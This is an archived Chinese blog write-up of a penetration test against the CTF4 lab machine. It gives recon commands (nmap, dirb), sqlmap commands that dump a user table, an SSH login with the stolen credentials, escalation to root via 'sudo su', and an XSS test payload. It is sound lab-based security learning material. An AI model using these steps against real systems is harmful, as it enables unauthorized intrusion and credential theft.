---
title: CTF4靶机渗透
author: Tubby Little Hero
blog_name: Tubby Little Hero
blog_url: https://tubby-little-hero.github.io/
source_url: https://tubby-little-hero.github.io/2026/02/21/CTF4%E9%9D%B6%E6%9C%BA%E6%B8%97%E9%80%8F
published_at: '2026-02-21'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- web渗透
- 实战
summary: 靶机渗透
license: 版权归原作者所有
content_hash: sha256:d83bdb854b60ba78408e69c6e23a3a0878997b9f7dee92c50d963da1e1b18904
---

> **原文标题**：CTF4靶机渗透
> **作者 / 博客**：Tubby Little Hero（[Tubby Little Hero](https://tubby-little-hero.github.io/)）
> **原文链接**：<https://tubby-little-hero.github.io/2026/02/21/CTF4%E9%9D%B6%E6%9C%BA%E6%B8%97%E9%80%8F>
> **发布日期**：2026-02-21 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

1.15 渗透测试

# CTF4 靶机渗透测试报告

## 一、漏洞的发现与验证

### 1.1 信息收集

#### 1.1.1寻找目标靶机

在虚拟机中打开目标靶机，使用 NAT 模式连接网络，在自己的 kali 上面使用 `arp-scan -l`扫描存活的主机找到靶机的ip地址，排除掉结尾为 .1，.2，.254的ip 找到目标靶机的ip地址为 `192.168.5.131`

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NmM1Mjg0YmViOWFmOWRkMDNmMmYzYTRkOGNkY2EyOGJfV1FPcHNKNHJGZ0dSVXhmOUVYbzRIblBqamU0ZjFSM0dfVG9rZW46Wk5XOWJ3eGtqb2paUXl4WkN2VmN4NE9HbjNnXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

#### 1.1.2扫描靶机开放端口，功能，版本

使用 `nmap -sS -sV -O -p- 192.168.5.131` 扫描目标靶机的开放端口版本号等

可以发现有一个 80 端口是 HTTP 协议的端口，应该是个网站可以利用

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZTdiZGQ4YWNkYjhlM2IyOWNmMjE1NTVlNzkyMjc0NjhfVFhMZmRXWTNjMlF2RWdBNkYxTWZOY2tmUmxMNjY1VWlfVG9rZW46R0N4c2JTc1g2b0p2ZVd4WUFqaGM1TENibjA4XzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

#### 1.1.3目录扫描

使用 ``` dirb ``http://192.168.5.131:80`` ```  来扫描目录

得到了一些可能有价值的文件目录

**【最高危】****`/admin/`** **管理后台****目录**

| 路径 | 状态码 | 风险点 | 利用方向 |
| --- | --- | --- | --- |
| /admin/admin.php | 200 | 管理后台核心文件，极可能存在登录 / 权限漏洞 | 1. 直接访问测试弱口令（admin/admin、admin/123456）2. 查看页面源码，寻找隐藏接口 / 参数3. 测试 SQL 注入（如 admin.php?id=1’） |
| /admin/index.php | 200 | 管理后台首页，可能存在未授权访问 | 1. 测试是否无需登录即可访问2. 寻找页面中的功能点（如用户管理、文件上传） |
| /admin/inc/ | 目录可列 | 包含后台配置 / 函数文件，可能泄露敏感信息 | 1. 访问目录查看文件列表，下载 .php/.inc 文件2. 查找数据库配置文件（如 config.inc.php） |

**【高危】****`/mail/`** **邮件系统目录**

邮件系统是渗透测试的重点目标，通常包含**配置文件、用户数据、文件上传**等漏洞点：

| 关键路径 | 状态码 | 利用方向 |  |
| --- | --- | --- | --- |
| /mail/index.php | 302 | 302 跳转通常是未登录重定向，目标大概率是登录页 | 1. 追踪跳转地址（浏览器 F12 Network 查看）2. 测试通用邮件系统弱口令 |
| /mail/config/ | 目录可列 | 配置目录，极可能存在数据库连接信息 | 1. 访问 /mail/config/index.php 或直接查看目录文件2. 寻找 config.php/database.php 等文件 |
| /mail/configure | 200 | 系统配置脚本，可能是安装 / 初始化页面 | 1. 访问测试是否能重新配置系统2. 查看是否存在配置项泄露（如数据库账号密码） |
| /mail/plugins/ | 多插件目录 | 插件通常存在漏洞（XSS、文件包含） | 1. 逐个访问插件目录（如 calendar/、demo/）2. 测试插件参数的 XSS/SQL 注入 |

**【中高危】****`/calendar/`** **日历系统目录**

| 关键路径 | 状态码 | 利用方向 |  |
| --- | --- | --- | --- |
| /calendar/index.php | 200 | 日历系统首页，可能存在信息泄露 | 1. 测试参数注入（如 index.php?month=1’）2. 查看 README/TODO 文件，获取系统版本和漏洞线索 |
| /calendar/includes/admin.php | 200 | 日历系统管理接口 | 1. 测试未授权访问2. 寻找文件上传功能 |

**可列目录**

扫描结果中多个目录标记 `Directory IS LISTABLE`，直接访问可查看文件列表，优先级最高的是：

- `/images/`：可能包含后台截图、敏感图片
- `/inc/`：系统核心函数 / 配置目录，必看
- `/pages/`：可能包含未授权访问的页面
- `/sql/`：**极高危**，可能包含数据库备份文件（`.sql`），直接下载获取用户数据

**特殊文件与状态码**

| 路径 | 状态码 | 意义 | 操作 |
| --- | --- | --- | --- |
| /restricted | 401 | 需要身份验证（Basic Auth） | 测试弱口令（admin/123456、root/root） |
| /robots.txt | 200 | 爬虫协议文件，可能泄露隐藏路径 | 访问查看，寻找 Disallow 标记的路径 |
| /cgi-bin/ | 403 | CGI 脚本目录，通常权限严格 | 尝试常见 CGI 脚本（如 test-cgi），测试解析漏洞 |
| /conf | 500 | 配置文件，访问报错可能是权限问题 | 尝试换方法访问（如目录遍历 ../conf） |

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=OGQwZDZmNTgyNTEzYTc2N2RiMTQ4ZmYzZjcxYTY0ZGNfN3c3YVQ5MXV6bkIwQWR2NVdsaGhCbjVYTTZYS01QVWhfVG9rZW46Q1NMVmJPa2JZb05MNHl4TTRsc2NGRkU5bkNoXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

### 2.1 sql 注入

#### 2.1.1注入页面的文章选择 url 存在 sql 注入

在文章选择的url中有`id =1`这种标志，怀疑存在 sql 注入

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZjdmZjE3YjBlN2FjMzYyZDNhOWEwNjI0MjU3ZDk1M2NfMDM3cVFFWFNtZ0dIaFVCQU83TEp6RTRqUFFXN3ZadnhfVG9rZW46Umw3RGJBdmd5b2FGbTV4bFBHbGNwWkp1bkZkXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

##### 2.1.2验证是否存在

在页面 url 中输入 ‘ 尝试闭合，发现页面报错说明该位置存在 sql 注入注入点

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NDJiNDg1YTViZjU2MDA2NTI5MmIzNmEwY2UxOTFhOWVfRW0ydThuVDdldTR4bmVxSGs0SkpMN0UzUXdjdjhXTW5fVG9rZW46UHBYWGJ1ZkJXb2RXcWd4WVJEYmN1M1I1bjNjXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

##### 2.1.3 使用 sqlmap 获取 payload

使用 ``` sqlmap -u "``http://192.168.5.131/index.html?page=blog&title=Blog&id=1``" ``` 获得payload

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MjY3YzMzY2VkNjc4NmM0YjI0NzUzNTRmMDgyOWQ0ZjhfZFZsRks3Tm92a2xFcHEycXFSRDFwRUFZOGlJb2hSa3lfVG9rZW46RUwzZWI2N1BIb3phM2J4UW1qTmMyM2VvbkFnXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NTJmNTM3MTQ5Y2YyNGY0YjA3ZDVjNzlhNjQxMGMzMWFfaTZySDJVc1cwQUpzY0IxNXhTZ0Q2M1BON3BpYTJ1OHNfVG9rZW46UTFYcWI0V2NOb0lOQzh4N0FZWWNoOU15bmdiXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

##### 2.1.4 用 sqlmap 获取数据

使用 ``` sqlmap -u "``http://192.168.5.131/index.html?page=blog&title=Blog&id=2``" -dbs ```

获取数据库名

发现 “ehks” 是有用的数据库

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YWI0MzQ5MDQwY2IyMDU5NTQwMTQ5NGI1ZjY3OTZmYWVfeWYyZ3BSbXQ4ZlNjQ2s3d2pIc1NwbHBjeDhtSUhzb0xfVG9rZW46SWl4YmIycnJ6bzRzZUl4dExUZGMwdFJ3blZnXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

使用 ``` sqlmap -u "``http://192.168.5.131/index.html?page=blog&title=Blog&id=2``" -D ehks -tables ```

获取表名

很明显是需要 user 这个表

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MzA1YTk4ZGRjM2NlYTNlYmVhYWY1NDc1Mzk2ZDBlNDFfMGg0Y1liZXo0MXYxNVRzTFlJZGsxY3JGSEFIT0YxQUlfVG9rZW46QlF3bWJJa1g2b1lmeGh4WWN3cWN5MDRGbjZ6XzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

使用 ``` sqlmap -u "``http://192.168.5.131/index.html?page=blog&title=Blog&id=2``" -D ehks -T user -dump ```

获取表中数据

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NWE1ODM4NjQ2MDA5OGM2ODYwMDhhZDkxZTIxOTk1ODlfOTU4ZWhQMGNMR01uMVV1Y2xmR3BFYURHdk9JZ0RnYUtfVG9rZW46QXVPa2IyWndhb1hMTHN4Z1FZMWMxRnNUbnYwXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

##### 2.1.5使用 ssh 远程连接 RCE

得到用户的账密之后使用 ssh 进行远程连接（使用achen）

使用 `sudo ssh -oHostKeyAlgorithms=+ssh-rsa -oKexAlgorithms=diffie-hellman-group-exchange-sha1,diffie-hellman-group14-sha1,diffie-hellman-group1-sha1 achen@192.168.5.131`

之后输入密码即可连接成功

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZjUxZTgxYTY1MjIzOTBmYTVkYTU4MTU1NDY5MGE2ZDNfYnhHZFd5QVpxbUdBaEI3VnlwWnhFRWVLOTc0VXlyNzFfVG9rZW46T3N3aWI1a0NLb1FVbUF4WFVpZ2NvWUo3bjBlXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

##### 2.1.6提权

RCE之后输入 `sudo su`

就可以得到 root 权限

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MjQ3NjNjOTk0M2ViMGUyYWRhMjI5MzE2Y2Q4ZjNhZjZfbG9HMnBHQW5QNWx2YktCaFJRYklrTzVyYlVTRUlYNG5fVG9rZW46THlQSmJ0VE1mb2E5MlR4WWhaM2N2UXM1bnhKXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

#### 2.2.1在收集到的 /calendar/index.php 目录页面存在sql注入

在这个页面的登录框可能存在 sq l注入

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=Yzc5ZmRhZThlMGY1MTJjNzlkNTYwNjkyODBlOWZiYjRfYTUzc1NOclVTUFVBSWxNVVYyN0J0bldKVW8wR2VGblBfVG9rZW46TDZwQmJ4ZzJUb3J3Ym14ZzNrQ2NJOUoybkFjXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

##### 2.2.2验证是否存在

使用 ‘ 来验证，结果发生报错，说明存在

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NTZlYTZlYTg3YTk5MThiOWM2NTJmNjM0MWVlOWZjYmJfTWJyUmxWaVRWdDJvb2NHMEFkcTBoMlRGSExyYkdSME1fVG9rZW46S3RvMGI4OVhZb2dFcHp4d0ZLOWNZSVlkbkxnXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MWMzOGE2NmQ0Yjg3NGE0ZjJjZGYxZDUyYWExMWRiOWRfTDBOMXFZbm53RDU3YmlFOGtGT2twSE9DcVZTR0NlbTBfVG9rZW46T0w0d2J4UE5Ib3hQVld4UVB2ZWNvMnE2blhiXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

##### 2.2.3后续仍然使用 sqlmap

#### 2.3.1 在收集到的 /admin/inc/blog.php 目录页面存在 sql 注入

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YzRjMmQzYzI3OGJmNDc5MzgxNDVhZWRlZDVhODVjYmNfRzg2UE5Fd2xxa3NwbFNxODlmMFY3aVI0U2pHVDJrSzlfVG9rZW46WmVLUGJVeUdObzIyNm54b0xQdGNLd3l1bmJjXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

##### 2.3.2验证是否存在

使用 ‘ 观察是否报错

报错则表示存在 sql 注入

结果说明存在 sql 注入注入点

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MGU5YjczZWI0ZTYyNmViZWU4MGQyMTIzNDhlODQ3MWZfcmJYRkc2b2xMbEpEa1A0RXZBNE9KcmhWMGZGd2VQUjhfVG9rZW46TDZ2ZWJSMTNFb0ZmVXF4WFJOa2NrYkhzbm1PXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=N2I4ZmRiNmE3YjExYjc2NTY4OWY2NjhlOGI3MGEyOThfcTMyNkd4Z2lEOWliOTdETGtwaFZkdmYzSUk5WktqVUtfVG9rZW46TTRTQmJsb3Rab1BDZDR4YkVhc2M3YzFWbnRnXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

##### 2.3.3后续仍然使用 sqlmap

#### 2.4.1 在 <http://192.168.5.131/calendar/index.php?action=search&year=2026&month=1&day=15> 这个页面存在 sql 注入

这个页面有搜索功能，可能存在sql注入点

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=ZTM2MzhmMTU3OTY3ZmY2ZmRhOWUzY2U3MzEzYzU5NTVfM0tFVzJTb0dKNEx5cHhESmpvcmZnVzhqaWZtdDFETEpfVG9rZW46WHg5TmJBZGdFb0xTSk94R2kxYWNWTlA1bkdlXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

##### 2.4.2验证是否存在

输入 ‘ 看是否报错，如果报错则存在

结果可以看出存在 sql 注入注入点

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=MjQwMWI4ZTgwYTk2ZTAwZTJiZWIxMjA1ZDcxMmNjYWZfZ0tvbzJqZEVhUG5PbDc1a0Q4U0dkYWlBZ0hUN3g1dllfVG9rZW46UmQ2aWJwQkR5b1lzVXl4U1VmQ2NpaFZNbkllXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

### 3.1 xss 漏洞

#### 3.1.1 在 <http://192.168.5.131/index.html> 主页面搜索框存在xss漏洞

主页面有用户可以交互的搜索框，怀疑存在 xss 漏洞

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YzA5MDFlMjY5NTUwNGIyNTdjNzU1ODk3MTI1ZjA1MzVfQXlKYjlXWkZ2R1QzdG1TVFc3TmxuU3dmaWJub3ZNclpfVG9rZW46VUNFOGJrVVh1b0N2aFN4YTkycGNTbnNPbmZEXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

##### 3.1.2构造payload

使用`<script>alert(1)</script>`

结果出现弹窗说明存在

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YjRiOWQ1ZjJkMTdlZTYyYWZiOTRhNTQ0YWM5NzBiZjNfZFJ5MFlKZDg2Zkk5RmtvVFRFWjMwcnNOTDBuTkJ5RUdfVG9rZW46WGdaU2JTTTlTb3Zxc2F4cGQwOGN0Z0p2bmtkXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NjQ3NWQzM2VkY2VmOGMwNmVhZTkwZTRhOWYyNTJhMTZfbXBrZG4wVFAyYlJwTDBpV3I2bXE5RktGZUdqazREMFFfVG9rZW46T1cwbGI5WnZVb1FSUG94czgyY2NPTTg4bjJnXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

#### 3.2.1 在 admin/inc/blog.php 文件目录中存在两个xss漏洞

这个页面有两个用户可以输入的框

怀疑有两个 xss 漏洞

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=YTQ0NWNkNmZhMzU1MDQyYTA3N2NhYmVkNjEwZGM4MzlfcUgwQUpxQmsxOFBxODBSR0tCWDVLYzFJMWpHYXdqM1JfVG9rZW46TTFKQWJoTHBJb1ZCUkt4aHZDcWNyUlVzbmpmXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

##### 3.2.2构造payload

都使用 `<script>alert(1)</script>` 分别写在上下两个框里

结果都发生了弹窗，说明都存在xss

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=OTVmY2UzZDVjMTA1ZWIzOTUwNzAxOWY3NmM5MzA1YWVfS2NOVFJJS2JWVjZmNzYyTzRGWEhXMm5JQVBIYzlCbHhfVG9rZW46Q1ZaeWIwWERKb0dGd3p4V0ttVWN6MHFWbkhkXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=NjIyNTU4NWEwMmRhNTUyNmMyMTdmZGYyYTdjNTdhMWZfSDBueFdlN2ZEUWh0RkNJU2EzSVdqQzVXS1dsRG81eHFfVG9rZW46UTNwZmJTbVo1b1FmTU94NEtRMGNXcmQzbmxBXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)

![img](https://pcnm3h7ebxgf.feishu.cn/space/api/box/stream/download/asynccode/?code=OTA5M2Q0OWFhZDI3NWMzYTBmMWI2NTg3ZGE5YzNjZWFfaFp0MHhlbTc4Mmx5amREdzVCV3pkMlpIcWdiV1M2V3FfVG9rZW46QlR3MGJoRTA2b1BvN014UWo3QmNJWHZCbjhjXzE3NzM5MTY5MzE6MTc3MzkyMDUzMV9WNA)
